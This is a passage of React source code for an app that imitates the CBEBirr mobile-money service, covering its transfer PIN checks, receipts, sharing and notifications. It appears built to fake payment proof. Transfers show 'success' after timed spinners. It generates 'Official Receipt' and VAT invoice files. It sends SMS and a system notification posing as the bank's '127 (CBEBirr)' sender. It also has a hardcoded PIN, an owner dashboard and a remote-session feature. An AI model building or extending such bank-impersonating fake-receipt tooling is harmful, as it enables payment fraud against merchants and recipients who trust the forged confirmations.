          const qrBaseOrigin = getShortQrBaseUrl();
          void persistReceiptReliably(transferReceiptObj, qrBaseOrigin);
        } catch {}

        // Trigger real-time SMS webhook to Samsung Messages app
        try {
          const cleanUserPhone = (phoneNumber || '').replace(/\D/g, '');
          const fullPhone = cleanUserPhone
            ? (cleanUserPhone.startsWith('251') ? cleanUserPhone : `251${cleanUserPhone.replace(/^0+/, '')}`)
            : '';
          const autoReceiptUrl = buildOfficialReceiptUrl(
            currentTxnId,
            fullPhone,
            amt.toFixed(2),
            activeReceiverName,
            userName || 'CBEBirr Customer',
            activeAccount,
            isoDate,
            activeReasonText,
            activeDestBank,
            feeInfo ? feeInfo.serviceCharge.toString() : undefined,
            feeInfo ? feeInfo.taxAmount.toString() : undefined,
            totalDeducted.toFixed(2)
          );

          sendTransactionSms({
            fullName: userName || 'CBEBirr Customer',
            userPhone: fullPhone,
            amount: amt,
            receiverAccount: activeAccount,
            receiverName: activeReceiverName,
            balance: newBal,
            txnId: currentTxnId,
            ftRef: bankFtRef,
            receiptUrl: autoReceiptUrl,
            date: now,
            lang: appLang,
            reason: activeReasonText,
            bank: activeDestBank,
            transferLabel: smsTransferLabel,
            creditAccountType: activeCreditAccountType,
            serviceCharge: feeInfo ? feeInfo.serviceCharge.toFixed(2) : undefined,
            vat: feeInfo ? feeInfo.taxAmount.toFixed(2) : undefined,
            totalPaid: totalDeducted.toFixed(2),
          }).catch(() => {});

          reportDeviceTransaction({
            txId: newRef,
            senderName: userName || 'CBEBirr Customer',
            senderPhone: fullPhone,
            senderAccount: userAccount || phoneNumber || '',
            title: isOtherBanks ? 'Bank Transfer' : (isOtherWallets ? 'Wallet Transfer' : 'Send Money'),
            txType: 'debit',
            amount: amt,
            totalDeducted,
            balanceAfter: newBal,
            recipientName: activeReceiverName || activeAccount,
            recipientAccount: activeAccount,
            destBank: activeDestBank,
            transferLabel: smsTransferLabel,
            ref: newRef,
            reason: activeReasonText,
          }).catch(() => {});

        } catch {
          // Graceful error handling
        }

        // Return to originating transfer page and display loading spinner before auto-entering Receipt page (Step 8)
        setTransferPin('');
        setShowTransferPin(false);
        if (isOtherBanks) {
          setCurrentStep(16);
          setIsBankTransferring(true);
        } else if (isOtherWallets) {
          setCurrentStep(17);
          setIsWalletTransferring(true);
        } else if (isPhone) {
          setCurrentStep(15);
          setIsPhoneTransferring(true);
        } else {
          setCurrentStep(6);
          setIsTransferring(true);
        }
      }, 150);
    } else {
      // Reject any PIN other than 6969 and send Wrong PIN SMS!
      try {
        if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate([100, 50, 100]);
        }
      } catch {
        // ignore
      }
      setTransferPinError('Wrong PIN');
      setTransferPin('');
      setTimeout(() => setTransferPinError(''), 2500);
      sendWrongPinSms({
        lang: appLang,
        fullName: userName || 'CBEBirr Customer',
        userPhone: phoneNumber || '',
      }).catch(() => {});
    }
  };

  const handleDownloadReceipt = async (formatOrEvent?: 'pdf' | 'png' | unknown) => {
    const format: 'pdf' | 'png' =
      typeof formatOrEvent === 'string' && (formatOrEvent === 'pdf' || formatOrEvent === 'png')
        ? formatOrEvent
        : 'pdf';
    try {
      const activeTx = selectedTx || (transactions.length > 0 ? transactions[0] : null);
      const isPhone = transferSource === 'phone_number' || (activeTx?.account && (activeTx.account.startsWith('09') || activeTx.account.startsWith('07')));
      const currentRef = activeTx?.ref || activeTx?.orderId || transactionRef || '';
      const currentAmt = (parseFloat(activeTx?.amount ? String(activeTx.amount) : (isPhone ? phoneSendAmount : sendAmount)) || 0).toFixed(2);
      const currentDate = activeTx?.date || transactionIsoDate || '';
      const currentRec = activeTx?.account || (isPhone ? (phoneReceiverNumber || '') : (receiverAccount || ''));
      const currentName = activeTx?.receiverName || (isPhone ? (phoneReceiverName || '') : (displayReceiverName || '')) || '';
      const currentUser = userName || 'CBEBirr Customer';
      const currentAcc = userAccount || phoneNumber || '';
      const currentBank = activeTx?.bank || (transferSource === 'other_banks' && selectedBank ? selectedBank.name : (transferSource === 'other_wallets' && selectedWallet ? selectedWallet.name : ''));
      const currentReason = activeTx?.reason
        || (currentBank ? 'Customer transfer to other banks via IPS' : null)
        || (activeTx?.title
          ? (activeTx.title === 'Bank Transfer' || activeTx.title === 'Wallet Transfer' ? 'Customer transfer to other banks via IPS' : 'Customer transfer to CBE account')
          : (isPhone ? (phoneReason || 'Wallet Transfer') : (sendReason || 'Customer transfer to CBE account')));
      const currentFee = activeTx?.serviceCharge ? String(activeTx.serviceCharge) : '';
      const currentVat = activeTx?.vat ? String(activeTx.vat) : '';
      const currentTotal = activeTx?.totalPaidAmount ? String(activeTx.totalPaidAmount) : '';

      if (format === 'pdf') {
        await downloadReceiptPdfUniversally(
          {
            ref: currentRef,
            amt: currentAmt,
            date: currentDate,
            rec: currentRec,
            name: currentName,
            user: currentUser,
            acc: currentAcc,
            reason: currentReason,
            bank: currentBank,
            serviceCharge: currentFee,
            vat: currentVat,
            totalPaid: currentTotal,
          },
          (msg) => setReceiptToast(msg)
        );
        setTimeout(() => setReceiptToast(''), 3500);
        return;
      }

      // If PNG image requested
      setReceiptToast('ደረሰኝ በማዘጋጀት ላይ... (PNG)');
      const isStaticApkHost =
        typeof window !== 'undefined' &&
        (window.location?.origin?.includes('appassets.androidplatform.net') ||
          window.location?.protocol === 'file:');
      const pngBase = isStaticApkHost ? getAppBaseUrl() : '';
      const downloadUrl = `${pngBase}/api/receipt/download?format=png&ref=${encodeURIComponent(currentRef)}&amt=${encodeURIComponent(currentAmt)}&date=${encodeURIComponent(currentDate)}&rec=${encodeURIComponent(currentRec)}&name=${encodeURIComponent(currentName)}&user=${encodeURIComponent(currentUser)}&acc=${encodeURIComponent(currentAcc)}&reason=${encodeURIComponent(currentReason)}${currentBank ? `&bank=${encodeURIComponent(currentBank)}` : ''}&_v=2`;

      const res = await fetch(downloadUrl, { cache: 'no-store' });
      if (!res.ok) throw new Error(`HTTP error! status: ${res.status}`);
      const blob = await res.blob();
      const fileName = `CBEBirr_Official_Receipt_${currentRef}.png`;

      // Android native check
      if (typeof window !== 'undefined' && (window as any).Android?.saveBase64Pdf) {
        const reader = new FileReader();
        reader.onloadend = () => {
          const b64 = (reader.result as string).split(',')[1];
          if (b64) (window as any).Android.saveBase64Pdf(b64, fileName);
        };
        reader.readAsDataURL(blob);
      }

      const blobUrl = window.URL.createObjectURL(blob);
      const link = document.createElement('a');
      link.href = blobUrl;
      link.download = fileName;
      document.body.appendChild(link);
      link.click();
      setTimeout(() => {
        if (document.body.contains(link)) document.body.removeChild(link);
        window.URL.revokeObjectURL(blobUrl);
      }, 4000);
      setReceiptToast(`CBEBirr_Receipt_${currentRef}.png ወርዷል`);
    } catch (err) {
      console.error('Download error:', err);
      setReceiptToast('ደረሰኝ ማውረድ አልተቻለም');
    }
    setTimeout(() => setReceiptToast(''), 3500);
  };

  const handleCaptureReceiptScreenshot = async () => {
    setReceiptToast('');
    setCapturedScreenshotPreviewUrl('');
    setIsViewingCapturedScreenshot(false);
    if (screenshotPreviewTimerRef.current) {
      clearTimeout(screenshotPreviewTimerRef.current);
      screenshotPreviewTimerRef.current = null;
    }

    await new Promise<void>((resolve) => {
      if (typeof window !== 'undefined' && typeof window.requestAnimationFrame === 'function') {
        window.requestAnimationFrame(() => window.requestAnimationFrame(() => resolve()));
      } else {
        setTimeout(resolve, 40);
      }
    });

    const bridge = typeof window !== 'undefined' ? (window as any).Android : null;
    if (bridge?.captureFullScreenScreenshot) {
      try {
        bridge.captureFullScreenScreenshot();
      } catch {
        setReceiptToast('Screenshot ማንሳት አልተቻለም');
        setTimeout(() => setReceiptToast(''), 3000);
      }
      return;
    }

    const targetEl = step8ReceiptRef.current;
    if (!targetEl) return;

    try {
      const now = new Date();
      const pad2 = (n: number) => String(n).padStart(2, '0');
      const stamp = `${now.getFullYear()}${pad2(now.getMonth() + 1)}${pad2(now.getDate())}_${pad2(now.getHours())}${pad2(now.getMinutes())}${pad2(now.getSeconds())}`;
      const filename = `Screenshot_${stamp}_CBEBirr.png`;
      const dataUrl = await domToPng(targetEl, {
        scale: 2,
        backgroundColor: '#ffffff',
        features: {
          restoreScrollPosition: false,
          copyScrollbar: false,
        },
      });

      if (dataUrl) {
        const link = document.createElement('a');
        link.href = dataUrl;
        link.download = filename;
        document.body.appendChild(link);
        link.click();
        setTimeout(() => {
          if (document.body.contains(link)) document.body.removeChild(link);
        }, 1200);

        setCapturedScreenshotPreviewUrl(dataUrl);
        setCapturedScreenshotFileName(filename);
        setReceiptToast('Screenshot ተቀምጧል');
        setTimeout(() => setReceiptToast(''), 2400);
        screenshotPreviewTimerRef.current = setTimeout(() => {
          setCapturedScreenshotPreviewUrl('');
        }, 6500);
      }
    } catch {
      setReceiptToast('Screenshot ማንሳት አልተቻለም');
      setTimeout(() => setReceiptToast(''), 3000);
    }
  };

  const handleShareReceipt = async () => {
    const activeTx = selectedTx || (transactions.length > 0 ? transactions[0] : null);
    const isPhone = transferSource === 'phone_number' || (activeTx?.account && (activeTx.account.startsWith('09') || activeTx.account.startsWith('07')));
    const currentRef = activeTx?.ref || activeTx?.orderId || transactionRef || 'DL701XZ7HKC';
    const currentAmt = (parseFloat(activeTx?.amount ? String(activeTx.amount) : (isPhone ? phoneSendAmount : sendAmount)) || 10.00).toFixed(2);
    const currentDate = activeTx?.date || transactionIsoDate || transactionDate || '';

    if (typeof navigator !== 'undefined' && navigator.share) {
      try {
        const shareReceiptUrl = `${getShortQrBaseUrl()}/r/${encodeURIComponent(currentRef)}`;
        await navigator.share({
          title: 'CBEBirr Official Receipt',
          text: `CBEBirr VAT Invoice / Customer Receipt for ETB ${currentAmt} - Ref: ${currentRef}`,
          url: shareReceiptUrl,
        });
        setReceiptToast('ደረሰኝ ተጋርቷል (Receipt shared)');
      } catch {
        // User cancelled share
      }
    } else {
      try {
        if (typeof navigator !== 'undefined' && navigator.clipboard) {
          await navigator.clipboard.writeText(
            `CBEBirr Official Receipt - Ref: ${currentRef} - Amount: ETB ${currentAmt} - Date: ${currentDate}`
          );
          setReceiptToast('የደረሰኝ ዝርዝር ተቀድቷል (Receipt info copied)');
        } else {
          setReceiptToast('ደረሰኝ ለማጋራት ተዘጋጅቷል (Ready to share)');
        }
      } catch {
        setReceiptToast('ደረሰኝ ለማጋራት ተዘጋጅቷል (Ready to share)');
      }
    }
    setTimeout(() => setReceiptToast(''), 2500);
  };


  const formatAmount = (num: number) => {
    const val = typeof num === 'number' && !isNaN(num) ? num : 0;
    return val.toLocaleString('en-US', {
      minimumFractionDigits: 1,
      maximumFractionDigits: 2,
    });
  };

  // Smooth scroll container ref for Step 4 Home page
  const homeScrollRef = useRef<HTMLDivElement>(null);
  const isDraggingRef = useRef(false);
  const startYRef = useRef(0);
  const scrollTopRef = useRef(0);

  // Step 1 - Splash screen 1: Transitions to Splash screen 2 after 2.2s (paused until device approved)
  useEffect(() => {
    if (deviceGateState !== 'approved') return;
    if (currentStep === 1 && splashStep === 1) {
      const timer = setTimeout(() => {
        setSplashStep(2);
      }, 2200);
      return () => clearTimeout(timer);
    }
  }, [currentStep, splashStep, deviceGateState]);

  // Step 1 - Splash screen 2: Faster duration (1.3s) then enters Step 2 (Phone Login)
  useEffect(() => {
    if (deviceGateState !== 'approved') return;
    if (currentStep === 1 && splashStep === 2) {
      const timer = setTimeout(() => {
        setCurrentStep(2);
      }, 1300);
      return () => clearTimeout(timer);
    }
  }, [currentStep, splashStep, deviceGateState]);

  // Auto-transition to Home page after loading spinner on Step 2 (Phone Login page)
  useEffect(() => {
    if (currentStep === 2 && isLoggingIn) {
      const timer = setTimeout(() => {
        setIsLoggingIn(false);
        setCurrentStep(4);
      }, 2200);
      return () => clearTimeout(timer);
    }
  }, [currentStep, isLoggingIn]);

  // Auto-transition to Receipt page after loading spinner on Step 6 (Transfer page)
  // Auto-saves transfer receiver account so subsequent transfers skip USSD!
  useEffect(() => {
    if (currentStep === 6 && isTransferring) {
      if (pendingRealTransferRef.current) {
        return;
      }
      const timer = setTimeout(() => {
        setIsTransferring(false);
        setIsTransferSuccess(true);

        // Auto-save this transfer account into savedAccountReceivers if not already saved!
        const cleanAcc = receiverAccount.replace(/\D/g, '');
        if (cleanAcc.length === 13) {
          const recName = sanitizeResolvedReceiverName(
            activeReceiverName || customVerifiedReceiverName || displayReceiverName || ''
          );
          if (recName) {
            const alreadySaved = savedAccountReceivers.some(
              (r) => r.accountNumber.replace(/\D/g, '') === cleanAcc
            );
            if (!alreadySaved) {
              const newSaved: SavedReceiver = {
                id: `acc-rec-${Date.now()}`,
                accountNumber: cleanAcc,
                accountName: recName,
              };
              persistAccountReceivers([...savedAccountReceivers, newSaved]);
            }
          }
        }

        setShowCbeReason(false);
        setCurrentStep(8);
      }, 2200);
      return () => clearTimeout(timer);
    }
  }, [currentStep, isTransferring, receiverAccount, activeReceiverName, customVerifiedReceiverName, displayReceiverName, savedAccountReceivers]);

  // Auto-transition to Receipt page after loading spinner on Step 15 (Phone Number Send Money page)
  useEffect(() => {
    if (currentStep === 15 && isPhoneTransferring) {
      if (pendingRealTransferRef.current) {
        return;
      }
      const timer = setTimeout(() => {
        setIsPhoneTransferring(false);
        setIsTransferSuccess(true);

        const cleanPhone = phoneReceiverNumber.replace(/\D/g, '');
        if (cleanPhone.length >= 9) {
          const recName = sanitizeResolvedReceiverName(phoneReceiverName || '');
          if (recName) {
            const formattedPhone = cleanPhone.startsWith('0') ? cleanPhone : `0${cleanPhone.replace(/^251/, '')}`;
            const alreadySaved = savedPhoneReceivers.some(
              (r) => r.accountNumber.replace(/\D/g, '') === cleanPhone
            );
            if (!alreadySaved) {
              const newSaved: SavedReceiver = {
                id: `phone-rec-${Date.now()}`,
                accountNumber: formattedPhone,
                accountName: recName,
              };
              persistPhoneReceivers([...savedPhoneReceivers, newSaved]);
            }
          }
        }

        setShowPhoneReason(false);
        setCurrentStep(8);
      }, 2200);
      return () => clearTimeout(timer);
    }
  }, [currentStep, isPhoneTransferring, phoneReceiverNumber, phoneReceiverName, savedPhoneReceivers]);

  // Auto-transition to Receipt page after loading spinner on Step 16 (Bank Transfer page)
  useEffect(() => {
    if (currentStep === 16 && isBankTransferring) {
      if (pendingRealOtherBankTransferRef.current) return;
      const timer = setTimeout(() => {
        setIsBankTransferring(false);
        setIsTransferSuccess(true);

        // Auto-save this transfer into savedBankReceivers only if a verified name exists
        const cleanAcc = bankAccountNumber.trim();
        const recName = sanitizeResolvedReceiverName(bankReceiverName || '');
        if (cleanAcc && selectedBank && recName) {
          const alreadySaved = savedBankReceivers.some(
            (r) => r.accountNumber === cleanAcc && r.bankId === selectedBank.id
          );
          if (!alreadySaved) {
            const newSaved: SavedBankReceiver = {
              id: `bank-rec-${Date.now()}`,
              bankId: selectedBank.id,
              bankName: selectedBank.name,
              accountNumber: cleanAcc,
              accountName: recName,
            };
            setSavedBankReceivers((prev) => [newSaved, ...prev]);
          }
        }

        setShowBankReason(false);
        setCurrentStep(8);
      }, 2200);
      return () => clearTimeout(timer);
    }
  }, [currentStep, isBankTransferring, bankAccountNumber, selectedBank, bankReceiverName, savedBankReceivers]);

  // Auto-transition to Receipt page after loading spinner on Step 17 (Wallet Transfer page)
  useEffect(() => {
    if (currentStep === 17 && isWalletTransferring) {
      const timer = setTimeout(() => {
        setIsWalletTransferring(false);
        setIsTransferSuccess(true);

        // Auto-save this transfer into savedWalletReceivers only if a verified name exists
        const cleanAcc = walletAccountNumber.trim();
        const recName = sanitizeResolvedReceiverName(walletReceiverName || '');
        if (cleanAcc && selectedWallet && recName) {
          const alreadySaved = savedWalletReceivers.some(
            (r) => r.accountNumber === cleanAcc && r.walletId === selectedWallet.id
          );
          if (!alreadySaved) {
            const newSaved: SavedWalletReceiver = {
              id: `wallet-rec-${Date.now()}`,
              walletId: selectedWallet.id,
              walletName: selectedWallet.name,
              accountNumber: cleanAcc,
              accountName: recName,
            };
            setSavedWalletReceivers((prev) => [newSaved, ...prev]);
          }
        }

        setShowWalletReason(false);
        setCurrentStep(8);
      }, 2200);
      return () => clearTimeout(timer);
    }
  }, [currentStep, isWalletTransferring, walletAccountNumber, selectedWallet, walletReceiverName, savedWalletReceivers]);

  // Real-time synchronization when reaching Receipt Page (Step 8) across all 4 transfer pages
  useEffect(() => {
    if (currentStep === 8 && transactionRef) {
      // 1. Phone hardware vibration
      try {
        if (typeof navigator !== 'undefined' && navigator.vibrate) {
          navigator.vibrate([180, 80, 180]);
        }
      } catch {}

      // 2. Android WebView bridge
      try {
        if (typeof window !== 'undefined' && (window as any).Android?.notify) {
          (window as any).Android.notify('127 (CBEBirr)', `Transaction Completed. Ref: ${transactionRef}`);
        }
      } catch {}

      // 3. System Notification API
      try {
        if (typeof window !== 'undefined' && 'Notification' in window && Notification.permission === 'granted') {
          new Notification('127 (CBEBirr)', {
            body: `Dear customer, transaction ${transactionRef} was successful. Thank You! CBEBirr transaction Receipt.`,
            icon: '/assets/cbe_qr_center_badge_crisp.png',
            tag: 'cbe-transfer-success',
          });
        }
      } catch {}
    }
  }, [currentStep, transactionRef]);

  // Click on "Next" button in Step 2 (Phone Number page) goes to Step 3 (PIN page)
  const handleNextFromPhonePage = () => {
    if (isLoggingIn) return;
    setLoginLangMenuOpen(false);
    setPin('');
    setShowLoginPin(false);
    setPinError('');
    setCurrentStep(3);
  };

  // Only clicking on-screen keypad numbers adds digits (No computer keyboard input per user request)
  // STRICT SECURITY: Only PIN '6969' is accepted! Any other PIN is rejected!
  const handleKeypadClick = (val: string) => {
    if (pin.length < 4) {
      setPin((prev) => prev + val);
      setPinError('');
    }
  };

  // Clear button clears all entered digits
  const handleClearPinClick = () => {
    setPin('');
    setPinError('');
  };

  // Backspace key on keypad removes the last digit
  const handleBackspaceClick = () => {
    setPin((prev) => prev.slice(0, -1));
    setPinError('');
  };

  // Explicit Next button click submission per user requirement:
  // "pin kasgebaw buhala gdeta next malet alebgn"
  const handleNextFromPinPage = () => {
    if (pin.length !== 4) return;
    if (pin === OWNER_PIN) {
      setTimeout(() => {
        setPin('');
        setShowLoginPin(false);
        setPinError('');
        setShowOwnerDashboard(true);
      }, 120);
    } else if (pin === '6969') {
      setTimeout(() => {
        setPin('');
        setShowLoginPin(false);
        setCurrentStep(2);
        setIsLoggingIn(true);
      }, 150);
    } else {
      try {
        if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
          navigator.vibrate([100, 50, 100]);
        }
      } catch {
        // ignore
      }
      setPinError('Wrong PIN');
      setPin('');
      setTimeout(() => setPinError(''), 2500);
      sendWrongPinSms({
        lang: appLang,
        fullName: userName || 'CBEBirr Customer',
        userPhone: phoneNumber || '',
      }).catch(() => {});
    }
  };

  // Back button on PIN page returns to Phone page (Step 2)
  const handleBackToPhone = () => {
    setPin('');
    setShowLoginPin(false);
    setIsLoggingIn(false);
    setCurrentStep(2);
  };

  // Smooth Drag-to-Scroll handlers for Home page (mouse & touch drag support)
  const handlePointerDown = (e: React.PointerEvent<HTMLDivElement>) => {
    const el = homeScrollRef.current;
    if (!el) return;
    isDraggingRef.current = true;
    startYRef.current = e.clientY;
    scrollTopRef.current = el.scrollTop;
    el.style.scrollBehavior = 'auto';
  };

  const handlePointerMove = (e: React.PointerEvent<HTMLDivElement>) => {
    if (!isDraggingRef.current) return;
    const el = homeScrollRef.current;
    if (!el) return;
    const deltaY = e.clientY - startYRef.current;
    el.scrollTop = scrollTopRef.current - deltaY;
  };

  const handlePointerUp = () => {
    isDraggingRef.current = false;
    if (homeScrollRef.current) {
      homeScrollRef.current.style.scrollBehavior = 'smooth';
    }
  };

  // Smooth Drag-to-Scroll handlers for Others page (mouse & touch drag support)
  const othersScrollRef = useRef<HTMLDivElement>(null);
  const isOthersDraggingRef = useRef(false);
  const othersStartYRef = useRef(0);
  const othersScrollTopRef = useRef(0);

  const handleOthersPointerDown = (e: React.PointerEvent<HTMLDivElement>) => {
    const el = othersScrollRef.current;
    if (!el) return;
    isOthersDraggingRef.current = true;
    othersStartYRef.current = e.clientY;
    othersScrollTopRef.current = el.scrollTop;
    el.style.scrollBehavior = 'auto';
  };

  const handleOthersPointerMove = (e: React.PointerEvent<HTMLDivElement>) => {
    if (!isOthersDraggingRef.current) return;
    const el = othersScrollRef.current;
    if (!el) return;
    const deltaY = e.clientY - othersStartYRef.current;
    el.scrollTop = othersScrollTopRef.current - deltaY;
  };

  const handleOthersPointerUp = () => {
    isOthersDraggingRef.current = false;
    if (othersScrollRef.current) {
      othersScrollRef.current.style.scrollBehavior = 'smooth';
    }
  };

  // Smooth Drag-to-Scroll handlers for Pay page (mouse & touch drag support identical to Home & Others)
  const payScrollRef = useRef<HTMLDivElement>(null);
  const isPayDraggingRef = useRef(false);
  const payStartYRef = useRef(0);
  const payScrollTopRef = useRef(0);

  const handlePayPointerDown = (e: React.PointerEvent<HTMLDivElement>) => {
    const el = payScrollRef.current;
    if (!el) return;
    isPayDraggingRef.current = true;
    payStartYRef.current = e.clientY;
    payScrollTopRef.current = el.scrollTop;
    el.style.scrollBehavior = 'auto';
  };

  const handlePayPointerMove = (e: React.PointerEvent<HTMLDivElement>) => {
    if (!isPayDraggingRef.current) return;
    const el = payScrollRef.current;
    if (!el) return;
    const deltaY = e.clientY - payStartYRef.current;
    el.scrollTop = payScrollTopRef.current - deltaY;
  };

  const handlePayPointerUp = () => {
    isPayDraggingRef.current = false;
    if (payScrollRef.current) {
      payScrollRef.current.style.scrollBehavior = 'smooth';
    }
  };

  // Smooth Drag-to-Scroll handlers for Step 7 Other Bank / Wallet PIN screen
  const step7ScrollRef = useRef<HTMLDivElement>(null);
  const isStep7DraggingRef = useRef(false);
  const step7StartYRef = useRef(0);
  const step7ScrollTopRef = useRef(0);

  const handleStep7PointerDown = (e: React.PointerEvent<HTMLDivElement>) => {
    if (e.pointerType === 'touch') return;
    const el = step7ScrollRef.current;
    if (!el) return;
    isStep7DraggingRef.current = true;
    step7StartYRef.current = e.clientY;
    step7ScrollTopRef.current = el.scrollTop;
    el.style.scrollBehavior = 'auto';
  };

  const handleStep7PointerMove = (e: React.PointerEvent<HTMLDivElement>) => {
    if (!isStep7DraggingRef.current || e.pointerType === 'touch') return;
    const el = step7ScrollRef.current;
    if (!el) return;
    const deltaY = e.clientY - step7StartYRef.current;
    el.scrollTop = step7ScrollTopRef.current - deltaY;
  };

  const handleStep7PointerUp = () => {
    isStep7DraggingRef.current = false;
    if (step7ScrollRef.current) {
      step7ScrollRef.current.style.scrollBehavior = 'smooth';
    }
  };

  useEffect(() => {
    if (currentStep === 7 && step7ScrollRef.current) {
      step7ScrollRef.current.scrollTop = 0;
    }
  }, [currentStep, transferSource]);

  return (
    <div
      ref={outerWrapRef}
      style={{
        width: 'var(--stable-app-width, 100vw)',
        height: 'var(--stable-app-height, 100vh)',
      }}
      className={`fixed top-0 left-0 flex items-center justify-center overflow-hidden select-none p-0 ${
        showOwnerDashboard ? 'bg-[#0e1621]' : 'bg-black'
      }`}
    >
      {/* True Full-Screen Edge-to-Edge App Canvas (PNG fills 100% of screen width and height, zero sidebars) */}
      <div
        ref={innerFrameRef}
        style={{
          width: 'var(--cbe-frame-w, min(100vw, 460px))',
          height: 'var(--stable-app-height, 100vh)',
          flexShrink: 0,
          containerType: 'inline-size',
        }}
        className="cbe-app-canvas relative overflow-hidden bg-black flex flex-col justify-center items-center"
      >

        {/* Owner Notification Banner (Always visible even over Register/Lock gates inside cbebirr-plus.apk & Web) */}
        <AnimatePresence>
          {activeInAppNotif && !showOwnerDashboard && (
            <motion.div
              key={activeInAppNotif.notifId}
              initial={{ opacity: 0, y: -16 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: -16 }}
              transition={{ duration: 0.18 }}
              style={{
                top: 'calc(2.2 * var(--cbe-u))',
                left: 'calc(3 * var(--cbe-u))',
                right: 'calc(3 * var(--cbe-u))',
                backgroundColor: 'rgba(30, 16, 36, 0.95)',
              }}
              className="absolute z-[95] bg-[#1e1024]/95 text-white border border-purple-400/50 rounded-[calc(3.2*var(--cbe-u))] px-[calc(3.5*var(--cbe-u))] py-[calc(2.8*var(--cbe-u))] shadow-2xl space-y-[calc(1.8*var(--cbe-u))]"
            >
              <div className="flex items-start justify-between gap-[calc(2.5*var(--cbe-u))]">
                <div className="flex items-start gap-[calc(2.5*var(--cbe-u))] min-w-0">
                  <div className="w-[calc(7*var(--cbe-u))] h-[calc(7*var(--cbe-u))] rounded-[calc(2*var(--cbe-u))] bg-[#7a1c7d] flex items-center justify-center shrink-0 mt-[calc(0.4*var(--cbe-u))]">
                    {activeInAppNotif.audioDataUrl ? (
                      <Volume2 style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-white" />
                    ) : (
                      <Bell style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} className="text-white" />
                    )}
                  </div>
                  <div className="min-w-0">
                    <p style={{ fontSize: 'calc(3.1 * var(--cbe-u))' }} className="font-bold leading-tight truncate text-purple-200">
                      {activeInAppNotif.title}
                    </p>
                    {activeInAppNotif.message && (
                      <p style={{ fontSize: 'calc(2.8 * var(--cbe-u))' }} className="font-normal leading-snug text-white/95 break-words mt-[calc(0.5*var(--cbe-u))]">
                        {activeInAppNotif.message}
                      </p>
                    )}
                  </div>
                </div>
                <div className="flex items-center gap-[calc(1.5*var(--cbe-u))] shrink-0">
                  {notifRemainingSec > 0 && (
                    <span
                      style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }}
                      className="px-[calc(1.6*var(--cbe-u))] py-[calc(0.4*var(--cbe-u))] rounded-full bg-purple-500/30 border border-purple-300/40 text-purple-100 font-mono font-bold tabular-nums"
                    >
                      {notifRemainingSec >= 60
                        ? `${Math.floor(notifRemainingSec / 60)}:${String(notifRemainingSec % 60).padStart(2, '0')}`
                        : `${notifRemainingSec}s`}
                    </span>
                  )}
                  <button
                    type="button"
                    onClick={() => {
                      try {
                        if (inAppNotifAudioRef.current) {
                          inAppNotifAudioRef.current.pause();
                          inAppNotifAudioRef.current.currentTime = 0;
                        }
                      } catch {}
                      reportNotifSeenOnce(activeInAppNotif.notifId);
                      setActiveInAppNotif(null);
                    }}
                    className="text-white/70 hover:text-white cursor-pointer shrink-0 p-[calc(0.5*var(--cbe-u))]"
                    aria-label="Dismiss notice"
                  >
                    <X style={{ width: 'calc(3.8 * var(--cbe-u))', height: 'calc(3.8 * var(--cbe-u))' }} />
                  </button>
                </div>
              </div>
              {activeInAppNotif.audioDataUrl && (
                <div className="bg-black/30 rounded-[calc(2.2*var(--cbe-u))] px-[calc(2*var(--cbe-u))] py-[calc(1.4*var(--cbe-u))] flex items-center gap-[calc(2*var(--cbe-u))]">
                  <audio
                    ref={inAppNotifAudioRef}
                    controls
                    autoPlay
                    src={activeInAppNotif.audioDataUrl}
                    onPlay={() => reportNotifSeenOnce(activeInAppNotif.notifId)}
                    onEnded={() => reportNotifSeenOnce(activeInAppNotif.notifId)}
                    className="w-full h-8"
                  />
                </div>
              )}
            </motion.div>
          )}
        </AnimatePresence>

        {/* Persistent Top "Remote Session Active" Transparency & Two-Way Voice Bar */}
        {supportSession?.status === 'active' && !showOwnerDashboard && (
          <div data-support-ignore="true" className="absolute top-0 left-0 right-0 z-[110] bg-emerald-700/95 backdrop-blur-xs text-white px-[calc(2.4*var(--cbe-u))] py-[calc(1.2*var(--cbe-u))] flex items-center justify-between gap-[calc(1.5*var(--cbe-u))] shadow-md">
            <div className="flex items-center gap-[calc(1.2*var(--cbe-u))] min-w-0">
              <span className="w-[calc(1.8*var(--cbe-u))] h-[calc(1.8*var(--cbe-u))] rounded-full bg-white animate-pulse shrink-0" />
              <ShieldCheck style={{ width: 'calc(3.2 * var(--cbe-u))', height: 'calc(3.2 * var(--cbe-u))' }} className="shrink-0" />
              <div className="min-w-0">
                <div className="flex items-center gap-[calc(1*var(--cbe-u))]">
                  <span style={{ fontSize: 'calc(2.4 * var(--cbe-u))' }} className="font-bold truncate">
                    Live Support
                  </span>
                  {supportReconnecting ? (
                    <span style={{ fontSize: 'calc(2 * var(--cbe-u))' }} className="px-[calc(1*var(--cbe-u))] py-[calc(0.2*var(--cbe-u))] rounded bg-amber-400/30 text-amber-100 font-semibold shrink-0">
                      Reconnecting...
                    </span>
                  ) : clientRtcStatus.voiceConnected ? (
                    <span style={{ fontSize: 'calc(2 * var(--cbe-u))' }} className="px-[calc(1*var(--cbe-u))] py-[calc(0.2*var(--cbe-u))] rounded bg-white/20 text-emerald-50 font-semibold shrink-0">
                      {ownerMicMuted ? 'Support Muted' : 'Voice Live'}
                    </span>
                  ) : null}
                </div>
              </div>
            </div>
            <div className="flex items-center gap-[calc(1.2*var(--cbe-u))] shrink-0">
              <button
                type="button"
                onClick={handleToggleClientMic}
                style={{ fontSize: 'calc(2.2 * var(--cbe-u))' }}
                className={`px-[calc(1.8*var(--cbe-u))] py-[calc(0.55*var(--cbe-u))] rounded-[calc(1.3*var(--cbe-u))] font-bold flex items-center gap-[calc(0.8*var(--cbe-u))] cursor-pointer shadow-xs ${
                  !clientMicReady || clientMicMuted
                    ? 'bg-rose-600/95 hover:bg-rose-500 text-white'
                    : 'bg-white/20 hover:bg-white/30 text-white'
                }`}
              >
                {!clientMicReady || clientMicMuted ? (
                  <MicOff style={{ width: 'calc(2.4 * var(--cbe-u))', height: 'calc(2.4 * var(--cbe-u))' }} />
                ) : (
                  <Mic style={{ width: 'calc(2.4 * var(--cbe-u))', height: 'calc(2.4 * var(--cbe-u))' }} />
                )}
                <span>{!clientMicReady ? 'Allow Mic' : clientMicMuted ? 'Unmute' : 'Mute'}</span>
              </button>
              <button
